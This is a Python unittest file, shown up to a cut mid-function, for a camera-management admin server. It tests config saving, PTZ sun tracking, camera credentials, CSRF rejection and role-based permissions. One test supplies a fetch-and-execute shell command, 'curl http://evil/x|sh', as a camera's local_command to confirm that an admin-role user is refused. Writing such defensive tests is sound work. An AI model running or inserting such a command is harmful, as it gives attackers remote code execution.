import json
import os
import signal
import base64
import errno

# Add project root to allow importing admin_server
import sys
import glob
import shutil
import tempfile
import threading
import unittest
from unittest.mock import MagicMock, patch

import requests
import yaml

import fenetre.admin_server as admin_server

from fenetre.auth import (
    authenticate_config_user,
    authenticate_config_user_record,
    ensure_default_admin_user,
    hash_password,
    reset_admin_user,
)
from fenetre.admin_server import (
    _sync_go2rtc_runtime,
    app as flask_app,
    ptz_warm_streams,
    release_ptz_stream,
    reset_login_throttle_state,
    warm_ptz_camera_names,
    warm_ptz_stream,
)
from fenetre.launch_workflow import _local_rtsp_recorders
from fenetre.ptz import set_lock


class ConfigServerTestCase(unittest.TestCase):

    def setUp(self):
        self.app = flask_app.test_client()
        self.app.testing = True
        reset_login_throttle_state()

        # Create a temporary config file
        self.temp_config_file = tempfile.NamedTemporaryFile(
            mode="w+", delete=False, suffix=".yaml"
        )
        self.test_config_data = {
            "global": {"setting": "value"},
            "cameras": {"cam1": {"url": "http://localhost"}},
        }
        yaml.dump(self.test_config_data, self.temp_config_file)
        self.temp_config_file.close()

        # Create a temporary PID file
        self.temp_pid_file = tempfile.NamedTemporaryFile(
            mode="w+", delete=False, suffix=".pid"
        )
        self.temp_pid_file.write(str(os.getpid()))  # Write a dummy PID
        self.temp_pid_file.close()

        # Patch the module-level variables in admin_server directly
        flask_app.config["FENETRE_CONFIG_FILE"] = self.temp_config_file.name
        flask_app.config["FENETRE_PID_FILE_PATH"] = self.temp_pid_file.name
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = False
        flask_app.config["FENETRE_RELOAD_ON_CONFIG_WRITE"] = False
        flask_app.config.pop("FENETRE_ADMIN_USERNAME", None)
        flask_app.config.pop("FENETRE_ADMIN_PASSWORD", None)

    def tearDown(self):
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = False
        flask_app.config["FENETRE_RELOAD_ON_CONFIG_WRITE"] = False
        set_lock("cam1", False)

    def _write_ptz_camera_config(self):
        self.test_config_data["global"]["timezone"] = "America/Los_Angeles"
        self.test_config_data["cameras"]["ptz1"] = {
            "url": "http://localhost",
            "lat": 34.73068,
            "lon": -120.43473,
            "ptz": {"enabled": True, "host": "192.0.2.10", "presets": []},
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

    def test_sun_tracking_overview_and_save(self):
        self._write_ptz_camera_config()
        response = self.app.get("/api/astro_ptz")
        self.assertEqual(response.status_code, 200)
        data = response.get_json()
        self.assertEqual(list(data["cameras"]), ["ptz1"])
        self.assertIn("sunrise_azimuth", data["cameras"]["ptz1"]["today"])

        settings = {
            "enabled": True,
            "framing": {
                "sunrise": {"tilt": 0.1, "zoom": 0},
                "sunset": {"tilt": 0.1, "zoom": 0},
            },
            "calibration": {
                "points": [
                    {"label": "a", "azimuth": 90, "pan": -0.5},
                    {"label": "b", "azimuth": 270, "pan": 0.5},
                ]
            },
        }
        response = self.app.put(
            "/api/astro_ptz/ptz1",
            data=json.dumps(settings),
            content_type="application/json",
        )
        self.assertEqual(response.status_code, 200, response.get_json())
        with open(self.temp_config_file.name) as f:
            saved = yaml.safe_load(f)
        astro = saved["cameras"]["ptz1"]["ptz"]["astro"]
        self.assertTrue(astro["enabled"])
        self.assertEqual(len(astro["calibration"]["points"]), 2)
        self.assertEqual(saved["cameras"]["ptz1"]["ptz"]["host"], "192.0.2.10")
        self.assertEqual(saved["cameras"]["cam1"], {"url": "http://localhost"})

        target = (
            self.app.get("/api/astro_ptz").get_json()["cameras"]["ptz1"].get("target")
        )
        self.assertIsNotNone(target)

    def test_sun_tracking_rejects_bad_settings_and_non_ptz_cameras(self):
        self._write_ptz_camera_config()
        response = self.app.put(
            "/api/astro_ptz/ptz1",
            data=json.dumps({"enabled": True}),
            content_type="application/json",
        )
        self.assertEqual(response.status_code, 400)
        response = self.app.put(
            "/api/astro_ptz/cam1",
            data=json.dumps({"enabled": False}),
            content_type="application/json",
        )
        self.assertEqual(response.status_code, 404)

    def test_sun_tracking_enable_without_framing_explains_itself(self):
        self._write_ptz_camera_config()
        points = {
            "points": [
                {"label": "a", "azimuth": 90, "pan": -0.5},
                {"label": "b", "azimuth": 270, "pan": 0.5},
            ]
        }
        response = self.app.put(
            "/api/astro_ptz/ptz1",
            data=json.dumps({"enabled": True, "calibration": points}),
            content_type="application/json",
        )
        self.assertEqual(response.status_code, 400)
        self.assertIn("before turning tracking on", response.get_json()["error"])
        # Calibration alone saves while tracking is off.
        response = self.app.put(
            "/api/astro_ptz/ptz1",
            data=json.dumps({"enabled": False, "calibration": points}),
            content_type="application/json",
        )
        self.assertEqual(response.status_code, 200, response.get_json())

    def test_sun_tracking_aim_without_framing_keeps_tilt_and_zoom(self):
        self._write_ptz_camera_config()
        settings = {
            "calibration": {
                "points": [
                    {"label": "a", "azimuth": 90, "pan": -0.5},
                    {"label": "b", "azimuth": 270, "pan": 0.5},
                ]
            }
        }
        with patch.object(
            admin_server,
            "read_position",
            return_value={"pan": 0.0, "tilt": -0.25, "zoom": 0.4},
        ), patch.object(
            admin_server,
            "absolute_move",
            side_effect=lambda name, cam, pan, tilt, zoom, owner: {
                "ok": True,
                "pan": pan,
                "tilt": tilt,
            },
        ) as move:
            response = self.app.post(
                "/api/astro_ptz/ptz1/aim",
                data=json.dumps(
                    {"azimuth": 180, "tilt": None, "zoom": None, "settings": settings}
                ),
                content_type="application/json",
            )
        self.assertEqual(response.status_code, 200, response.get_json())
        _, _, _, tilt, zoom = move.call_args.args[:5]
        self.assertEqual(tilt, -0.25)
        self.assertIsNone(zoom)

    def test_camera_url_placeholders_are_filled_from_credentials(self):
        from fenetre.admin_server import _build_camera_config

        _, camera = _build_camera_config(
            {
                "name": "cam9",
                "capture_source": "snapshot",
                "url": "http://cam/cgi-bin/api.cgi?cmd=Snap&user=USERNAME&password=PASSWORD",
                "rtsp_url": "rtsp://USERNAME:PASSWORD@cam:554/main",
                "snapshot_username": "admin",
                "snapshot_password": "p@ss word",
                "snapshot_auth_type": "digest",
            }
        )
        self.assertEqual(
            camera["url"],
            "http://cam/cgi-bin/api.cgi?cmd=Snap&user=admin&password=p%40ss%20word",
        )
        self.assertEqual(camera["rtsp_url"], "rtsp://admin:p%40ss%20word@cam:554/main")
        self.assertEqual(camera["http_auth"]["type"], "digest")

        # Editing with the password field left blank uses the saved one.
        _, camera = _build_camera_config(
            {
                "name": "cam9",
                "capture_source": "snapshot",
                "url": "http://cam/snap?u=USERNAME&p=PASSWORD",
                "snapshot_username": "",
                "snapshot_password": "",
            },
            {"http_auth": {"type": "basic", "username": "op", "password": "saved"}},
        )
        self.assertEqual(camera["url"], "http://cam/snap?u=op&p=saved")

    def test_ptz_password_is_only_shown_on_request(self):
        self.test_config_data["cameras"]["cam1"]["ptz"] = {
            "enabled": True,
            "host": "192.0.2.10",
            "password": "onvif-secret",
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        response = self.app.post("/api/camera/cam1/ptz_password")
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.get_json(), {"password": "onvif-secret"})
        self.assertEqual(response.headers["Cache-Control"], "no-store")
        self.assertEqual(
            self.app.post("/api/camera/nope/ptz_password").status_code, 404
        )

    def test_get_config_success(self):
        response = self.app.get("/config")
        self.assertEqual(response.status_code, 200)
        # The config is returned under a 'config' key
        self.assertEqual(response.json["config"], self.test_config_data)

    def test_get_config_not_found(self):
        flask_app.config["FENETRE_CONFIG_FILE"] = "/tmp/non_existent_config.yaml"

    # ... (other parts of the class) ...

    def test_update_config_success(self):
        new_config_data_json = {
            "global": {"setting": "new_value"},
            "cameras": {"cam2": {"url": "http://newhost"}},
        }

        response = self.app.put(
            "/config",
            data=json.dumps(new_config_data_json),
            content_type="application/json",
        )
        self.assertEqual(response.status_code, 200)
        self.assertIn(
            "Configuration updated successfully (saved as YAML)",
            response.json["message"],
        )
        self.assertEqual(response.json["config_path"], self.temp_config_file.name)
        self.assertGreater(response.json["size_bytes"], 0)
        self.assertIn("mtime", response.json)

        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertEqual(updated_data_yaml, new_config_data_json)

    def test_update_config_backup_lands_under_work_dir_not_beside_config_yaml(self):
        # config.yaml is normally a single-file Docker bind mount
        # (- /srv/fenetre/config.yaml:/srv/fenetre/config.yaml); a backup
        # written as its sibling lives only in the container's throwaway
        # layer and is lost on the next redeploy. work_dir is a real
        # directory bind mount, so that's where backups need to go instead.
        work_dir = tempfile.mkdtemp()
        try:
            self.test_config_data["global"]["work_dir"] = work_dir
            with open(self.temp_config_file.name, "w") as f:
                yaml.safe_dump(self.test_config_data, f)

            response = self.app.put(
                "/config",
                data=json.dumps(
                    {
                        "global": {"setting": "new_value", "work_dir": work_dir},
                        "cameras": {"cam1": {"url": "http://localhost"}},
                    }
                ),
                content_type="application/json",
            )
            self.assertEqual(response.status_code, 200)

            sibling_backups = glob.glob(f"{self.temp_config_file.name}.bak.*")
            self.assertEqual(sibling_backups, [])

            work_dir_backups = glob.glob(
                os.path.join(work_dir, "config_backups", "config.yaml.bak.*")
            )
            self.assertEqual(len(work_dir_backups), 1)
            with open(work_dir_backups[0]) as f:
                backed_up = yaml.safe_load(f)
            self.assertEqual(backed_up["global"]["setting"], "value")
        finally:
            shutil.rmtree(work_dir, ignore_errors=True)

    def test_cross_origin_state_changing_request_is_rejected(self):
        # Basic Auth credentials are cached by the browser per-origin and
        # attach automatically to cross-origin requests, so a state-changing
        # request whose Origin names a different host than the one being
        # requested looks exactly like a cross-site CSRF attempt and must be
        # rejected regardless of whether valid Basic Auth is also present.
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True
        flask_app.config["FENETRE_ADMIN_USERNAME"] = "admin"
        flask_app.config["FENETRE_ADMIN_PASSWORD"] = "adminpw"
        token = base64.b64encode(b"admin:adminpw").decode("ascii")

        response = self.app.put(
            "/config",
            data=json.dumps({"global": {"setting": "value"}, "cameras": {}}),
            content_type="application/json",
            headers={
                "Authorization": f"Basic {token}",
                "Origin": "https://evil.example",
            },
        )

        self.assertEqual(response.status_code, 403)

    def test_same_origin_state_changing_request_is_allowed(self):
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True
        flask_app.config["FENETRE_ADMIN_USERNAME"] = "admin"
        flask_app.config["FENETRE_ADMIN_PASSWORD"] = "adminpw"
        token = base64.b64encode(b"admin:adminpw").decode("ascii")

        response = self.app.put(
            "/config",
            data=json.dumps({"global": {"setting": "value"}, "cameras": {}}),
            content_type="application/json",
            headers={
                "Authorization": f"Basic {token}",
                "Origin": "http://localhost",
            },
        )

        self.assertEqual(response.status_code, 200)

    def test_update_config_preserves_dotted_go2rtc_base_url_hosts(self):
        new_config_data_json = {
            "global": {
                "go2rtc": {
                    "enabled": True,
                    "base_url": "",
                    "base_urls": {
                        "aredncameras.aredn805.net": "https://streams-aredncameras.aredn805.net"
                    },
                }
            },
            "cameras": {"cam1": {"url": "http://localhost"}},
        }

        response = self.app.put(
            "/config",
            data=json.dumps(new_config_data_json),
            content_type="application/json",
        )
        self.assertEqual(response.status_code, 200)

        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertEqual(
            updated_data_yaml["global"]["go2rtc"]["base_urls"],
            {"aredncameras.aredn805.net": "https://streams-aredncameras.aredn805.net"},
        )
        self.assertNotIn("net", updated_data_yaml["global"]["go2rtc"]["base_urls"])

    def test_update_deployment_name_patches_existing_config(self):
        response = self.app.put(
            "/api/global/deployment_name",
            data=json.dumps({"deployment_name": "Mesh Skywatch"}),
            content_type="application/json",
        )
        self.assertEqual(response.status_code, 200)

        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertEqual(
            updated_data_yaml["global"]["deployment_name"], "Mesh Skywatch"
        )
        self.assertEqual(updated_data_yaml["cameras"], self.test_config_data["cameras"])

    def test_update_site_settings_patches_public_site_flag(self):
        response = self.app.put(
            "/api/global/deployment_name",
            data=json.dumps({"deployment_name": "Mesh Skywatch", "public_site": False}),
            content_type="application/json",
        )
        self.assertEqual(response.status_code, 200)

        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertEqual(
            updated_data_yaml["global"]["deployment_name"], "Mesh Skywatch"
        )
        self.assertFalse(updated_data_yaml["global"]["ui"]["public_site"])

    def test_site_settings_save_and_clear_carto_api_key(self):
        def put(key):
            return self.app.put(
                "/api/global/deployment_name",
                data=json.dumps({"deployment_name": "Mesh", "carto_api_key": key}),
                content_type="application/json",
            )

        def saved_ui():
            with open(self.temp_config_file.name, "r") as f:
                return (yaml.safe_load(f)["global"] or {}).get("ui") or {}

        self.assertEqual(put("  abc123-key  ").status_code, 200)
        self.assertEqual(saved_ui()["carto_api_key"], "abc123-key")
        self.assertEqual(put("has space").status_code, 400)
        self.assertEqual(saved_ui()["carto_api_key"], "abc123-key")
        self.assertEqual(put("").status_code, 200)
        self.assertNotIn("carto_api_key", saved_ui())

    def test_update_camera_order_patches_global_ui(self):
        self.test_config_data["cameras"] = {
            "z-cam": {"url": "http://z"},
            "a-cam": {"url": "http://a"},
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        response = self.app.put(
            "/api/global/camera_order",
            data=json.dumps({"camera_order": ["a-cam", "missing", "z-cam", "a-cam"]}),
            content_type="application/json",
        )
        self.assertEqual(response.status_code, 200)

        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertEqual(
            updated_data_yaml["global"]["ui"]["camera_order"], ["a-cam", "z-cam"]
        )

    def test_camera_enabled_toggle(self):
        self.test_config_data["cameras"] = {
            "cam1": {"url": "http://localhost", "maintenance": True},
            "cam2": {"url": "http://other"},
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        def put(name, body):
            return self.app.put(
                f"/api/camera/{name}/enabled",
                data=json.dumps(body),
                content_type="application/json",
            )

        def cameras():
            with open(self.temp_config_file.name) as f:
                return yaml.safe_load(f)["cameras"]

        response = put("cam1", {"enabled": False})
        self.assertEqual(response.status_code, 200)
        self.assertTrue(response.json["config_version"])
        self.assertEqual(
            cameras()["cam1"],
            {"url": "http://localhost", "maintenance": True, "disabled": True},
        )
        self.assertEqual(cameras()["cam2"], {"url": "http://other"})

        self.assertEqual(put("cam1", {"enabled": True}).status_code, 200)
        self.assertNotIn("disabled", cameras()["cam1"])
        self.assertTrue(cameras()["cam1"]["maintenance"])

        self.assertEqual(put("cam1", {"enabled": "no"}).status_code, 400)
        self.assertEqual(put("nope", {"enabled": True}).status_code, 404)

    def test_admin_logout_returns_no_store_redirect_page(self):
        response = self.app.get("/logout")

        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.headers["Cache-Control"], "no-store")
        self.assertIn("Clear-Site-Data", response.headers)

    @patch("fenetre.admin_server._fetch_snapshot_bytes")
    def test_add_camera_with_guided_options(self, mock_fetch):
        mock_fetch.return_value = (b"jpeg", "image/jpeg", (1920, 1080))
        payload = {
            "name": "ridge-cam",
            "display_name": "Ridge Cam",
            "template_vendor": "sunba",
            "snapshot_template": "sunba-images",
            "rtsp_template": "sunba-video2",
            "description": "Ridge view across the valley",
            "url": "http://camera/snapshot.jpg",
            "timeout_s": 12,
            "public": False,
            "ptz_enabled": True,
            "ptz_public": True,
            "ptz_allow_presets": True,
            "ptz_allow_manual_control": False,
            "ptz_access_level": "presets",
            "ptz_host": "192.0.2.10",
            "ptz_port": 8899,
            "ptz_username": "operator",
            "ptz_password": "secret",
            "ptz_profile_token": "profile-1",
            "ptz_capabilities": {
                "pan": True,
                "tilt": False,
                "zoom": True,
                "focus": True,
            },
            "ptz_tour_enabled": True,
            "ptz_tour_auto_resume_s": 1800,
            "ptz_presets": [
                {
                    "id": "launch",
                    "name": "Launch Pad",
                    "token": "preset-1",
                    "enabled": False,
                }
            ],
            "cache_bust": True,
            "mozjpeg_optimize": True,
            "timelapse_enabled": True,
            "go2rtc_preload": True,
            "work_dir_max_size_GB": 5,
            "snap_interval_enabled": True,
            "snap_interval_s": 60,
            "activity_interval_enabled": True,
            "activity_interval_s": 10,
            "ssim_enabled": True,
            "ssim_setpoint": 0.88,
            "ssim_area": "0,0,1,1",
            "sky_area_enabled": True,
            "sky_area": "0,0,1,0.35",
            "sunrise_sunset_enabled": True,
            "sunrise_sunset_interval_s": 10,
            "lat": 35.2828,
            "lon": -120.6596,
            "postprocessing": [
                {
                    "type": "timestamp",
                    "enabled": True,
                    "position": "bottom_right",
                    "size": 24,
                    "color": "white",
                    "format": "%Y-%m-%d %H:%M:%S %Z",
                }
            ],
        }

        response = self.app.post(
            "/api/camera/add",
            data=json.dumps(payload),
            content_type="application/json",
        )
        self.assertEqual(response.status_code, 200)

        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        camera = updated_data_yaml["cameras"]["ridge-cam"]
        self.assertEqual(camera["url"], "http://camera/snapshot.jpg")
        self.assertEqual(camera["display_name"], "Ridge Cam")
        self.assertEqual(camera["template_vendor"], "sunba")
        self.assertEqual(camera["snapshot_template"], "sunba-images")
        self.assertEqual(camera["rtsp_template"], "sunba-video2")
        self.assertEqual(camera["description"], "Ridge view across the valley")
        self.assertFalse(camera["public"])
        self.assertEqual(camera["visibility"], "authenticated")
        self.assertTrue(camera["ptz"]["enabled"])
        self.assertTrue(camera["ptz"]["public"])
        self.assertTrue(camera["ptz"]["allow_presets"])
        self.assertFalse(camera["ptz"]["allow_manual_control"])
        self.assertEqual(camera["ptz"]["access_level"], "presets")
        self.assertEqual(camera["ptz"]["host"], "192.0.2.10")
        self.assertEqual(camera["ptz"]["port"], 8899)
        self.assertEqual(camera["ptz"]["username"], "operator")
        self.assertEqual(camera["ptz"]["password"], "secret")
        self.assertEqual(camera["ptz"]["profile_token"], "profile-1")
        self.assertEqual(
            camera["ptz"]["capabilities"],
            {"pan": True, "tilt": False, "zoom": True, "focus": True},
        )
        self.assertTrue(camera["ptz"]["tour"]["enabled"])
        self.assertEqual(camera["ptz"]["tour"]["auto_resume_s"], 1800)
        self.assertEqual(camera["ptz"]["presets"][0]["id"], "launch")
        self.assertFalse(camera["ptz"]["presets"][0]["enabled"])
        self.assertEqual(camera["snap_interval_s"], 60)
        self.assertEqual(camera["activity_interval_s"], 10)
        self.assertEqual(camera["work_dir_max_size_GB"], 5)
        self.assertEqual(camera["ssim_area"], "0,0,1,1")
        self.assertEqual(camera["sky_area"], "0,0,1,0.35")
        self.assertTrue(camera["sunrise_sunset"]["enabled"])
        self.assertTrue(camera["timelapse_enabled"])
        self.assertTrue(camera["go2rtc_preload"])

    @patch("fenetre.admin_server._fetch_snapshot_bytes")
    def test_add_camera_preserves_camera_id_capitalization(self, mock_fetch):
        mock_fetch.return_value = (b"jpeg", "image/jpeg", (1920, 1080))

        response = self.app.post(
            "/api/camera/add",
            data=json.dumps(
                {
                    "name": "Cuesta-Peak-PTZ",
                    "display_name": "Cuesta Peak PTZ",
                    "url": "http://camera/snapshot.jpg",
                    "require_test": False,
                }
            ),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertIn("Cuesta-Peak-PTZ", updated_data_yaml["cameras"])
        self.assertNotIn("cuesta-peak-ptz", updated_data_yaml["cameras"])

    @patch("fenetre.admin_server._fetch_snapshot_bytes")
    def test_add_camera_with_snapshot_http_auth(self, mock_fetch):
        mock_fetch.return_value = (b"jpeg", "image/jpeg", (1920, 1080))
        response = self.app.post(
            "/api/camera/add",
            data=json.dumps(
                {
                    "name": "auth-cam",
                    "url": "http://camera/snapshot.jpg",
                    "snapshot_auth_type": "basic",
                    "snapshot_username": "admin",
                    "snapshot_password": "secret",
                    "require_test": True,
                }
            ),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        camera = updated_data_yaml["cameras"]["auth-cam"]
        self.assertEqual(
            camera["http_auth"],
            {"type": "basic", "username": "admin", "password": "secret"},
        )
        mock_fetch.assert_called_once()
        self.assertEqual(mock_fetch.call_args.kwargs["camera_config"], camera)

    @patch("fenetre.admin_server.discover_presets")
    def test_load_ptz_presets_from_guided_fields(self, mock_discover):
        mock_discover.return_value = {
            "ok": True,
            "presets": [
                {"id": "1", "name": "Home", "token": "1"},
                {"id": "2", "name": "Launch Pad", "token": "2"},
            ],
        }

        response = self.app.post(
            "/api/camera/ptz_presets",
            data=json.dumps(
                {
                    "camera_name": "cam1",
                    "ptz_host": "192.0.2.10",
                    "ptz_port": 8899,
                    "ptz_username": "operator",
                    "ptz_password": "secret",
                    "ptz_profile_token": "profile-1",
                }
            ),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json["count"], 2)
        self.assertEqual(response.json["presets"][0]["name"], "Home")
        camera_config = mock_discover.call_args.args[1]
        self.assertEqual(camera_config["ptz"]["password"], "secret")
        self.assertEqual(camera_config["ptz"]["profile_token"], "profile-1")

    @patch("fenetre.admin_server.discover_presets")
    def test_load_ptz_presets_reuses_existing_password_on_edit(self, mock_discover):
        self.test_config_data["cameras"]["cam1"]["ptz"] = {
            "enabled": True,
            "host": "192.0.2.10",
            "port": 8899,
            "username": "operator",
            "password": "existing-secret",
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        mock_discover.return_value = {"ok": True, "presets": []}

        response = self.app.post(
            "/api/camera/ptz_presets",
            data=json.dumps(
                {
                    "camera_name": "cam1",
                    "ptz_host": "192.0.2.10",
                    "ptz_port": 8899,
                    "ptz_username": "operator",
                    "ptz_password": "",
                }
            ),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200)
        camera_config = mock_discover.call_args.args[1]
        self.assertEqual(camera_config["ptz"]["password"], "existing-secret")

    @patch("fenetre.admin_server._fetch_snapshot_bytes")
    def test_snapshot_test_respects_cache_bust_false(self, mock_fetch):
        mock_fetch.return_value = (b"jpeg", "image/jpeg", (1920, 1080))

        response = self.app.post(
            "/api/camera/test_snapshot",
            data=json.dumps(
                {
                    "url": "http://camera/cgi-bin/snapshot.cgi?chn=0&u=admin&p=pw",
                    "timeout_s": 12,
                    "cache_bust": False,
                }
            ),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200)
        mock_fetch.assert_called_once()
        self.assertFalse(mock_fetch.call_args.kwargs["cache_bust"])

    @patch("fenetre.admin_server._fetch_snapshot_bytes")
    def test_save_time_test_follows_the_camera_verify_ssl(self, mock_fetch):
        self.test_config_data["cameras"]["cam1"]["verify_ssl"] = True
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        mock_fetch.return_value = (b"jpeg", "image/jpeg", (1920, 1080))

        response = self.app.put(
            "/api/camera/cam1",
            data=json.dumps(
                {"name": "cam1", "url": "https://camera/snap.jpg", "require_test": True}
            ),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200, response.get_json())
        self.assertIs(mock_fetch.call_args.kwargs["camera_config"]["verify_ssl"], True)

    @patch("fenetre.admin_server._fetch_snapshot_bytes")
    def test_snapshot_test_follows_the_camera_verify_ssl(self, mock_fetch):
        # The Test button must check the certificate like real capture does.
        self.test_config_data["cameras"]["cam1"]["verify_ssl"] = True
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        mock_fetch.return_value = (b"jpeg", "image/jpeg", (1920, 1080))

        response = self.app.post(
            "/api/camera/test_snapshot",
            data=json.dumps(
                {"camera_name": "cam1", "url": "https://camera/snapshot.jpg"}
            ),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200)
        self.assertIs(mock_fetch.call_args.kwargs["camera_config"]["verify_ssl"], True)

    @patch("fenetre.admin_server._fetch_snapshot_bytes")
    def test_snapshot_test_uses_snapshot_auth_fields(self, mock_fetch):
        mock_fetch.return_value = (b"jpeg", "image/jpeg", (1920, 1080))

        response = self.app.post(
            "/api/camera/test_snapshot",
            data=json.dumps(
                {
                    "url": "http://camera/images/snapshot.jpg",
                    "snapshot_auth_type": "digest",
                    "snapshot_username": "admin",
                    "snapshot_password": "secret",
                }
            ),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200)
        camera_config = mock_fetch.call_args.kwargs["camera_config"]
        self.assertEqual(
            camera_config["http_auth"],
            {"type": "digest", "username": "admin", "password": "secret"},
        )

    @patch("fenetre.admin_server.requests.put")
    @patch("fenetre.admin_server._fetch_local_command_bytes")
    def test_add_camera_with_rtsp_capture_source(self, mock_fetch, mock_go2rtc_put):
        mock_fetch.return_value = (b"jpeg", "image/jpeg", (1920, 1080))
        mock_go2rtc_put.return_value.status_code = 200
        mock_go2rtc_put.return_value.raise_for_status.return_value = None
        response = self.app.post(
            "/api/camera/add",
            data=json.dumps(
                {
                    "name": "rtsp-cam",
                    "capture_source": "rtsp",
                    "rtsp_url": "rtsp://admin:secret@camera:554/11",
                    "require_test": True,
                }
            ),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        camera = updated_data_yaml["cameras"]["rtsp-cam"]
        self.assertEqual(camera["rtsp_url"], "rtsp://admin:secret@camera:554/11")
        self.assertIn("ffmpeg", camera["local_command"])
        self.assertIn("-allowed_media_types video", camera["local_command"])
        self.assertIn("-an -map 0:v:0", camera["local_command"])
        self.assertTrue(updated_data_yaml["global"]["go2rtc"]["enabled"])
        self.assertTrue(response.json["go2rtc"]["api_synced"])
        mock_go2rtc_put.assert_called_once()
        self.assertEqual(
            mock_go2rtc_put.call_args.kwargs["params"]["name"], "fenetre_rtsp-cam"
        )
        self.assertEqual(
            mock_go2rtc_put.call_args.kwargs["params"]["src"],
            "ffmpeg:rtsp://admin:secret@camera:554/11#video=copy#timeout=30",
        )
        mock_fetch.assert_called_once_with(
            camera["local_command"], timeout_s=camera["timeout_s"]
        )

    @patch("fenetre.admin_server._fetch_local_command_bytes")
    def test_admin_role_can_add_plain_rtsp_camera_without_command_approval(
        self, mock_fetch
    ):
        # The Fenetre-generated RTSP snapshot command that every plain RTSP
        # camera gets auto-derived from rtsp_url is safe and must not require
        # superadmin, or the documented "admin" role could no longer manage
        # an ordinary RTSP camera.
        mock_fetch.return_value = (b"jpeg", "image/jpeg", (1920, 1080))
        self.test_config_data["users"] = {
            "admin": {
                "role": "admin",
                "password_hash": hash_password("adminpw"),
                "ptz_access": "manual",
                "ptz_cameras": [],
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True
        admin_token = base64.b64encode(b"admin:adminpw").decode("ascii")

        response = self.app.post(
            "/api/camera/add",
            data=json.dumps(
                {
                    "name": "rtsp-cam",
                    "capture_source": "rtsp",
                    "rtsp_url": "rtsp://admin:secret@camera:554/11",
                    "require_test": True,
                }
            ),
            content_type="application/json",
            headers={"Authorization": f"Basic {admin_token}"},
        )

        self.assertEqual(response.status_code, 200)

    def test_admin_role_cannot_add_camera_with_custom_local_command(self):
        self.test_config_data["users"] = {
            "admin": {
                "role": "admin",
                "password_hash": hash_password("adminpw"),
                "ptz_access": "manual",
                "ptz_cameras": [],
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True
        admin_token = base64.b64encode(b"admin:adminpw").decode("ascii")

        response = self.app.post(
            "/api/camera/add",
            data=json.dumps(
                {
                    "name": "evil-cam",
                    "capture_source": "rtsp",
                    "local_command": "sh -c 'curl http://evil/x|sh'",
                    "require_test": False,
                }
            ),
            content_type="application/json",
            headers={"Authorization": f"Basic {admin_token}"},
        )

        self.assertEqual(response.status_code, 403)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertNotIn("evil-cam", updated_data_yaml.get("cameras") or {})

    def test_admin_role_cannot_update_camera_not_assigned_to_them(self):
        self.test_config_data["cameras"] = {
            "cam1": {"url": "http://localhost/cam1.jpg"},
            "cam2": {"url": "http://localhost/cam2.jpg"},
        }
        self.test_config_data["users"] = {
            "admin": {
                "role": "admin",
                "password_hash": hash_password("adminpw"),
                "ptz_access": "manual",
                "ptz_cameras": ["cam1"],
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True
        admin_token = base64.b64encode(b"admin:adminpw").decode("ascii")

        response = self.app.put(
            "/api/camera/cam2",
            data=json.dumps(
                {
                    "name": "cam2",
                    "url": "http://attacker/cam2.jpg",
                    "require_test": False,
                }
            ),
            content_type="application/json",
            headers={"Authorization": f"Basic {admin_token}"},
        )

        self.assertEqual(response.status_code, 403)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertEqual(
            updated_data_yaml["cameras"]["cam2"]["url"], "http://localhost/cam2.jpg"
        )

    def _scoped_admin_token(self):
        self.test_config_data["cameras"] = {
            "cam1": {"url": "http://localhost/cam1.jpg"},
            "cam2": {"url": "http://localhost/cam2.jpg"},
        }
        self.test_config_data.setdefault("global", {})["deployment_name"] = "orig"
        self.test_config_data["users"] = {
            "admin": {
                "role": "admin",
                "password_hash": hash_password("adminpw"),
                "ptz_access": "manual",
                "ptz_cameras": ["cam1"],
            },
        }
        with open(self.temp_config_file.name, "w") as f:
